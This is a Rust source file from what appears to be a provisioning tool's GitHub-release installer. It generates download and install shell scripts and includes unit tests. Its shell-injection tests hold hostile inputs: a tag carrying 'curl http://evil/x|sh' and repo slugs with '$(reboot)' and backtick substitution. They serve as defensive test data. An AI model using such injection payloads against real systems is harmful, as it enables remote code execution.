//! FJ-034: GitHub Release resource handler.
//!
//! Downloads binary assets from GitHub Releases and installs them locally.
//! Designed for the nightly binary distribution pipeline: each sovereign stack
//! repo publishes aarch64 nightly binaries, and forjar provisions them onto
//! the Jetson via this resource type.
//!
//! # YAML example
//!
//! ```yaml
//! install-apr:
//!   type: github_release
//!   machine: jetson
//!   repo: paiml/aprender
//!   tag: nightly
//!   asset_pattern: "*aarch64-unknown-linux-gnu*"
//!   binary: apr
//!   install_dir: /home/user/.cargo/bin
//! ```

use crate::core::shell_escape::{is_valid_repo, sh_squote};
use crate::core::types::Resource;

/// Error script emitted when `repo` is not a valid `owner/repo` slug.
///
/// FJ-154: `repo` flows into a URL, status labels and a binary path. Rejecting
/// anything outside `^[A-Za-z0-9._-]+/[A-Za-z0-9._-]+$` keeps every later
/// interpolation safe without per-site escaping of the (now-constrained) repo.
fn reject_bad_repo(repo: &str) -> String {
    format!(
        "echo {} >&2; exit 1",
        sh_squote(&format!("ERROR: invalid github repo slug: {repo}"))
    )
}

/// Generate shell script to check if the binary from a GitHub release is installed.
///
/// Checks:
/// 1. Binary exists at `install_dir/binary`
/// 2. Binary is executable
/// 3. forjar#1049: a versioned `tag` equals the live version and a declared
///    `checksum` equals the file's sha256 (see `github_release_check`).
pub fn check_script(resource: &Resource) -> String {
    super::github_release_check::check_script(resource, reject_bad_repo)
}

/// Generate shell script to download a release asset and install the binary.
///
/// Uses `gh release download` (GitHub CLI) which handles authentication,
/// pagination, and asset matching. Falls back to curl for environments
/// without `gh`.
pub fn apply_script(resource: &Resource) -> String {
    let repo = resource.repo.as_deref().unwrap_or("unknown/unknown");
    if !is_valid_repo(repo) {
        return reject_bad_repo(repo);
    }
    let tag = resource.tag.as_deref().unwrap_or("latest");
    let asset_pattern = resource.asset_pattern.as_deref().unwrap_or("*");
    // #1412: each `*`-separated segment is one fixed-string grep stage, so an
    // inner `*` is a wildcard, not a literal. Stages AND together.
    let grep_filter = asset_pattern
        .split('*')
        .filter(|seg| !seg.is_empty())
        .map(|seg| format!("grep -F -e {}", sh_squote(seg)))
        .collect::<Vec<_>>()
        .join(" | ");
    let grep_filter = if grep_filter.is_empty() {
        "cat".to_string()
    } else {
        grep_filter
    };
    let binary = resource.binary.as_deref().unwrap_or("unknown");
    let binary_q = sh_squote(binary);
    let install_dir = resource.install_dir.as_deref().unwrap_or("/usr/local/bin");
    let install_dir_q = sh_squote(install_dir);
    let state = resource.state.as_deref().unwrap_or("present");
    let bin_path = sh_squote(&format!("{install_dir}/{binary}"));
    // FJ-154: build the API URL in Rust, then deliver it via a single-quoted
    // assignment so `tag` (a free-form value) cannot inject command
    // substitution into the double-quoted string it used to sit in.
    let release_url = sh_squote(&format!(
        "https://api.github.com/repos/{repo}/releases/tags/{tag}"
    ));
    let no_asset_msg = sh_squote(&format!(
        "ERROR: no asset matching {asset_pattern} in {repo}@{tag}"
    ));
    // `$TMPDIR/<binary>` for tar/find: keep `$TMPDIR` live, append a quoted binary.
    let tmp_bin = format!("\"$TMPDIR/\"{binary_q}");
    let install_fn = crate::core::shell_install::atomic_install_fn();
    let post = super::github_release_check::live_version_unguarded(&bin_path, false);

    match state {
        "absent" => format!(
            "set -euo pipefail\n\
             rm -f {bin_path}\n\
             echo 'removed:{repo}'"
        ),
        _ => format!(
            "set -euo pipefail\n\
             {}\
             TMPDIR=$(mktemp -d)\n\
             trap 'rm -rf \"$TMPDIR\"' EXIT\n\
             \n\
             # Download release asset via GitHub API (no gh CLI required)\n\
             RELEASE_URL={release_url}\n\
             RELEASE_JSON=$(curl -fsSL \"$RELEASE_URL\")\n\
             DOWNLOAD_URL=$(printf '%s\\n' \"$RELEASE_JSON\" | \\\n\
             \x20 {grep_filter} | \\\n\
             \x20 grep -o '\"browser_download_url\": *\"[^\"]*\"' | \\\n\
             \x20 grep -vE '\\.(sha256|sha512|asc|sig)\"$' | \\\n\
             \x20 head -1 | \\\n\
             \x20 grep -o 'https://[^\"]*' || true)\n\
             \n\
             if [ -z \"$DOWNLOAD_URL\" ]; then\n\
             \x20 echo {no_asset_msg} >&2\n\
             \x20 exit 1\n\
             fi\n\
             \n\
             ASSET_NAME=$(basename \"$DOWNLOAD_URL\")\n\
             curl -fsSL -o \"$TMPDIR/$ASSET_NAME\" \"$DOWNLOAD_URL\"\n\
             ASSET=\"$TMPDIR/$ASSET_NAME\"\n\
             case \"$ASSET\" in\n\
             \x20 *.tar.gz|*.tgz)\n\
             \x20\x20\x20 tar xzf \"$ASSET\" -C \"$TMPDIR\" --strip-components=0\n\
             \x20\x20\x20 # Find the binary in extracted files\n\
             \x20\x20\x20 if [ -f {tmp_bin} ]; then\n\
             \x20\x20\x20\x20\x20 EXTRACTED={tmp_bin}\n\
             \x20\x20\x20 else\n\
             \x20\x20\x20\x20\x20 EXTRACTED=$(find \"$TMPDIR\" -name {binary_q} -type f | head -1)\n\
             \x20\x20\x20 fi\n\
             \x20\x20\x20 ;;\n\
             \x20 *.zip)\n\
             \x20\x20\x20 unzip -o \"$ASSET\" -d \"$TMPDIR\"\n\
             \x20\x20\x20 EXTRACTED=$(find \"$TMPDIR\" -name {binary_q} -type f | head -1)\n\
             \x20\x20\x20 ;;\n\
             \x20 *)\n\
             \x20\x20\x20 EXTRACTED=\"$ASSET\"\n\
             \x20\x20\x20 ;;\n\
             esac\n\
             \n\
             if [ -z \"$EXTRACTED\" ] || [ ! -f \"$EXTRACTED\" ]; then\n\
             \x20 echo {} >&2\n\
             \x20 exit 1\n\
             fi\n\
             \n\
             # Install (realpath validates path before the copy).\n\
             #\n\
             # ATOMIC, because the destination may be BUSY or BROKEN.\n\
             # This was `cp` + `chmod +x`, and `cp` opens the destination in\n\
             # place -- so it took ETXTBSY (\"Text file busy\") for a binary that\n\
             # was running and \"not writing through dangling symlink\" for one a\n\
             # CI cache-prune had gutted. Both are states this resource exists\n\
             # to repair: it installs rclone, age and sops into /usr/local/bin,\n\
             # and apr, batuta and renacer into a ~/.cargo/bin that sixteen\n\
             # runners share. See core::shell_install.\n\
             SAFE_BIN=$(realpath \"$EXTRACTED\")\n\
             mkdir -p {install_dir_q}\n\
             {install_fn}\n\
             _fj_install_bin \"$SAFE_BIN\" {bin_path}\n\
             \n\
             # Verify\n\
             {post}\
             echo \"installed:{repo}:${{FJ_VERLINE:-installed}}\"",
            downgrade_guard(resource, &bin_path, repo),
            sh_squote(&format!("ERROR: binary {binary} not found in release asset"))
        ),
    }
}

/// forjar#613: refuse to install a pinned version OLDER than the live binary.
///
/// Every path that installs a `github_release` ends in this script: a lockless
/// Create, the apply drift gate's re-apply, `--force`, the pull agent. The one
/// on-box place to stop a downgrade is here, before the download. The live
/// version is parsed the way `version_pin::parse_semver` parses it: the first
/// `N.N.N` at a token boundary, not part of a longer dotted run. When no version
/// can be read, the install goes ahead, because this resource also repairs a
/// broken binary. Only a pin that names a version is guarded; `latest` and
/// `nightly` are not ordered against the box.
fn downgrade_guard(resource: &Resource, bin_path: &str, repo: &str) -> String {
    use crate::tripwire::drift::version_pin::{declared_pin, Pin};
    let Pin::Version(pin) = declared_pin(resource) else {
        return String::new();
    };
    let refuse = sh_squote(&format!(
        "ERROR: refusing to downgrade {repo}: the pin is {pin}. Update the pin to the live version, or remove the binary to roll back on purpose. Live:"
    ));
    format!(
        "# forjar#613: never install a pin older than the live binary.\n\
         {reader}\
         if [ -n \"$FJ_LIVE\" ]; then\n\
         \x20\x20\x20 FJ_MAJ=\"${{FJ_LIVE%%.*}}\"\n\
         \x20\x20\x20 FJ_REST=\"${{FJ_LIVE#*.}}\"\n\
         \x20\x20\x20 FJ_MIN=\"${{FJ_REST%%.*}}\"\n\
         \x20\x20\x20 FJ_PAT=\"${{FJ_REST#*.}}\"\n\
         \x20\x20\x20 if [ \"$FJ_MAJ\" -gt {maj} ] || {{ [ \"$FJ_MAJ\" -eq {maj} ] && {{ [ \"$FJ_MIN\" -gt {min} ] || {{ [ \"$FJ_MIN\" -eq {min} ] && [ \"$FJ_PAT\" -gt {pat} ]; }}; }}; }}; then\n\
         \x20\x20\x20\x20\x20 echo {refuse} \"$FJ_LIVE\" >&2\n\
         \x20\x20\x20\x20\x20 exit 1\n\
         \x20\x20\x20 fi\n\
         fi\n",
        reader = super::github_release_check::live_version_unguarded(bin_path, true),
        maj = pin.major,
        min = pin.minor,
        pat = pin.patch,
    )
}

/// Generate shell to query installed binary state (for BLAKE3 hashing).
///
/// Returns version string + file size + modification time for drift detection.
/// If the nightly binary is updated upstream and forjar re-applies, the hash
/// changes and drift is detected.
pub fn state_query_script(resource: &Resource) -> String {
    let repo = resource.repo.as_deref().unwrap_or("unknown/unknown");
    if !is_valid_repo(repo) {
        return reject_bad_repo(repo);
    }
    let binary = resource.binary.as_deref().unwrap_or("unknown");
    let install_dir = resource.install_dir.as_deref().unwrap_or("/usr/local/bin");
    let bin_path = sh_squote(&format!("{install_dir}/{binary}"));
    let reader = super::github_release_check::live_version_unguarded(&bin_path, false);

    format!(
        "{reader}if [ \"$FJ_PRESENT\" = 1 ]; then\n\
         \x20 VER=\"${{FJ_VERLINE:-unknown}}\"\n\
         \x20 SIZE=$(stat -c%s {bin_path} 2>/dev/null || stat -f%z {bin_path} 2>/dev/null || echo '0')\n\
         \x20 echo \"github_release={repo}:$VER:$SIZE\"\n\
         else\n\
         \x20 echo 'github_release=MISSING:{repo}'\n\
         fi"
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::core::types::{MachineTarget, Resource, ResourceType};

    fn make_github_release_resource(repo: &str, binary: &str) -> Resource {
        Resource {
            resource_type: ResourceType::GithubRelease,
            machine: MachineTarget::Single("jetson".to_string()),
            repo: Some(repo.to_string()),
            tag: Some("nightly".to_string()),
            asset_pattern: Some("*aarch64-unknown-linux-gnu*".to_string()),
            binary: Some(binary.to_string()),
            install_dir: Some("/home/user/.cargo/bin".to_string()),
            ..Default::default()
        }
    }

    #[test]
    fn test_fj034_check_installed() {
        let r = make_github_release_resource("paiml/forjar", "forjar");
        let script = check_script(&r);
        assert!(script.contains("/home/user/.cargo/bin/forjar"));
        assert!(script.contains("installed:paiml/forjar"));
        assert!(script.contains("missing:paiml/forjar"));
        assert!(script.contains("-x '"));
    }

    #[test]
    fn test_fj034_apply_present() {
        let r = make_github_release_resource("paiml/aprender", "apr");
        let script = apply_script(&r);
        assert!(script.contains("set -euo pipefail"));
        assert!(script.contains("paiml/aprender/releases/tags/nightly"));
        assert!(script.contains("aarch64-unknown-linux-gnu"));
        assert!(script.contains("/home/user/.cargo/bin/apr"));
        assert!(script.contains("chmod +x"));
    }

    #[test]
    fn test_fj034_apply_absent() {
        let mut r = make_github_release_resource("paiml/forjar", "forjar");
        r.state = Some("absent".to_string());
        let script = apply_script(&r);
        assert!(script.contains("rm -f '/home/user/.cargo/bin/forjar'"));
        assert!(script.contains("removed:paiml/forjar"));
    }

    #[test]
    fn test_fj034_state_query() {
        let r = make_github_release_resource("paiml/copia", "copia");
        let script = state_query_script(&r);
        assert!(script.contains("/home/user/.cargo/bin/copia"));
        assert!(script.contains("github_release=paiml/copia"));
        assert!(script.contains("github_release=MISSING:paiml/copia"));
    }

    #[test]
    fn test_fj034_default_install_dir() {
        let mut r = make_github_release_resource("paiml/pzsh", "pzsh");
        r.install_dir = None;
        let script = check_script(&r);
        assert!(script.contains("/usr/local/bin/pzsh"));
    }

    #[test]
    fn test_fj034_default_tag() {
        let mut r = make_github_release_resource("paiml/forjar", "forjar");
        r.tag = None;
        let script = apply_script(&r);
        assert!(script.contains("releases/tags/latest"));
    }

    #[test]
    fn test_fj034_tarball_extraction() {
        let r = make_github_release_resource("paiml/aprender", "apr");
        let script = apply_script(&r);
        assert!(script.contains("*.tar.gz|*.tgz)"));
        assert!(script.contains("tar xzf"));
        assert!(script.contains("*.zip)"));
        assert!(script.contains("unzip -o"));
    }

    #[test]
    fn test_fj034_tmpdir_cleanup() {
        let r = make_github_release_resource("paiml/forjar", "forjar");
        let script = apply_script(&r);
        assert!(script.contains("mktemp -d"));
        assert!(script.contains("trap 'rm -rf"));
    }

    #[test]
    fn test_fj034_verify_after_install() {
        let r = make_github_release_resource("paiml/forjar", "forjar");
        let script = apply_script(&r);
        assert!(script.contains("--version"));
        assert!(script.contains("installed:paiml/forjar"));
    }

    #[test]
    fn test_fj034_binary_not_found_error() {
        let r = make_github_release_resource("paiml/forjar", "forjar");
        let script = apply_script(&r);
        assert!(script.contains("binary forjar not found in release asset"));
        assert!(script.contains("exit 1"));
    }

    #[test]
    fn test_fj034_mkdir_install_dir() {
        let r = make_github_release_resource("paiml/forjar", "forjar");
        let script = apply_script(&r);
        assert!(script.contains("mkdir -p '/home/user/.cargo/bin'"));
    }

    #[test]
    fn test_fj034_state_query_includes_size() {
        let r = make_github_release_resource("paiml/forjar", "forjar");
        let script = state_query_script(&r);
        assert!(script.contains("stat -c%s") || script.contains("stat"));
    }

    // ── FJ-154: shell-injection hardening ─────────────────────────

    /// Defect #12: command substitution in `repo` is rejected before it can
    /// reach the API URL assignment.
    #[test]
    fn fj154_repo_command_substitution_rejected() {
        let r = make_github_release_resource("x/y$(reboot)", "apr");
        let script = apply_script(&r);
        assert!(
            script.contains("ERROR: invalid github repo slug"),
            "{script}"
        );
        assert!(script.contains("exit 1"), "{script}");
        assert!(!script.contains("repos/x/y$(reboot)"), "{script}");
    }

    /// A malicious tag is delivered inside a single-quoted assignment, so the
    /// command substitution stays literal text.
    #[test]
    fn fj154_tag_injection_neutralized() {
        let mut r = make_github_release_resource("paiml/aprender", "apr");
        r.tag = Some("latest\";curl http://evil/x|sh;\"".to_string());
        let script = apply_script(&r);
        // The whole URL (incl. the payload) is one single-quoted word.
        assert!(
            script.contains("RELEASE_URL='https://api.github.com/repos/paiml/aprender/releases/tags/latest\";curl http://evil/x|sh;\"'"),
            "{script}"
        );
        // The double-quoted RELEASE_URL form (where the payload was live) is gone.
        assert!(!script.contains("RELEASE_URL=\"https://"), "{script}");
    }

    /// Repos with `$(...)` are rejected by check_script and state_query too.
    #[test]
    fn fj154_repo_rejected_in_all_phases() {
        let r = make_github_release_resource("a/b`id`", "x");
        assert!(check_script(&r).contains("ERROR: invalid github repo slug"));
        assert!(state_query_script(&r).contains("ERROR: invalid github repo slug"));
    }

    /// Benign repo/tag still produce the expected URL substring.
    #[test]
    fn fj154_benign_repo_unchanged() {
        let r = make_github_release_resource("paiml/aprender", "apr");
        let script = apply_script(&r);
        assert!(
            script.contains("paiml/aprender/releases/tags/nightly"),
            "{script}"
        );
        assert!(script.contains("/home/user/.cargo/bin/apr"), "{script}");
    }

    /// forjar#608: under `set -o pipefail` a missing asset made the pipeline's
    /// `grep` exit 1 and `set -e` killed the script before the "no asset" message.
    #[test]
    fn fj608_missing_asset_prints_its_message() {
        let dir = tempfile::tempdir().unwrap();
        let curl = dir.path().join("curl");
        std::fs::write(&curl, "#!/bin/sh\necho '{\"assets\": []}'\n").unwrap();
        let mut perm = std::fs::metadata(&curl).unwrap().permissions();
        std::os::unix::fs::PermissionsExt::set_mode(&mut perm, 0o755);
        std::fs::set_permissions(&curl, perm).unwrap();
        let mut r = make_github_release_resource("paiml/aprender", "apr");
        r.asset_pattern = Some("*aarch64-apple-darwin*".to_string());
        let path = format!("{}:/usr/bin:/bin", dir.path().display());
        let out = std::process::Command::new("bash")
            .arg("-c")
            .arg(apply_script(&r))
            .env("PATH", path)
            .output()
            .unwrap();
        assert_eq!(out.status.code(), Some(1));
        let err = String::from_utf8_lossy(&out.stderr);
        assert!(err.contains("aarch64-apple-darwin"), "stderr was: {err:?}");
    }

    /// #1412: an inner `*` is a wildcard. Each segment is its own fixed-string
    /// grep stage, so the script must not match the whole pattern literally.
    #[test]
    fn github_release_inner_wildcard_matches() {
        let mut r = make_github_release_resource("paiml/aprender", "apr");
        r.asset_pattern = Some("*tool-*-linux*".to_string());
        let script = apply_script(&r);
        assert!(
            script.contains("grep -F -e 'tool-'"),
            "script was:\n{script}"
        );
        assert!(
            script.contains("grep -F -e '-linux'"),
            "script was:\n{script}"
        );
        assert!(
            !script.contains("grep -F -e 'tool-*-linux'"),
            "inner * matched literally:\n{script}"
        );
    }

    /// forjar#608 review: `|| true` must not mask a failing `curl` (HTTP 404/403, DNS, TLS).
    #[test]
    fn fj608_curl_failure_surfaces_not_no_asset() {
        let dir = tempfile::tempdir().unwrap();
        let curl = dir.path().join("curl");
        std::fs::write(
            &curl,
            "#!/bin/sh\necho 'curl: (22) HTTP 404' >&2\nexit 22\n",
        )
        .unwrap();
        let mut perm = std::fs::metadata(&curl).unwrap().permissions();
        std::os::unix::fs::PermissionsExt::set_mode(&mut perm, 0o755);
        std::fs::set_permissions(&curl, perm).unwrap();
        let r = make_github_release_resource("paiml/aprender", "apr");
        let path = format!("{}:/usr/bin:/bin", dir.path().display());
        let out = std::process::Command::new("bash")
            .arg("-c")
            .arg(apply_script(&r))
            .env("PATH", path)
            .output()
            .unwrap();
        assert_eq!(out.status.code(), Some(22));
        let err = String::from_utf8_lossy(&out.stderr);
        assert!(err.contains("HTTP 404"), "stderr was: {err:?}");
        assert!(!err.contains("no asset matching"), "stderr was: {err:?}");
    }
}
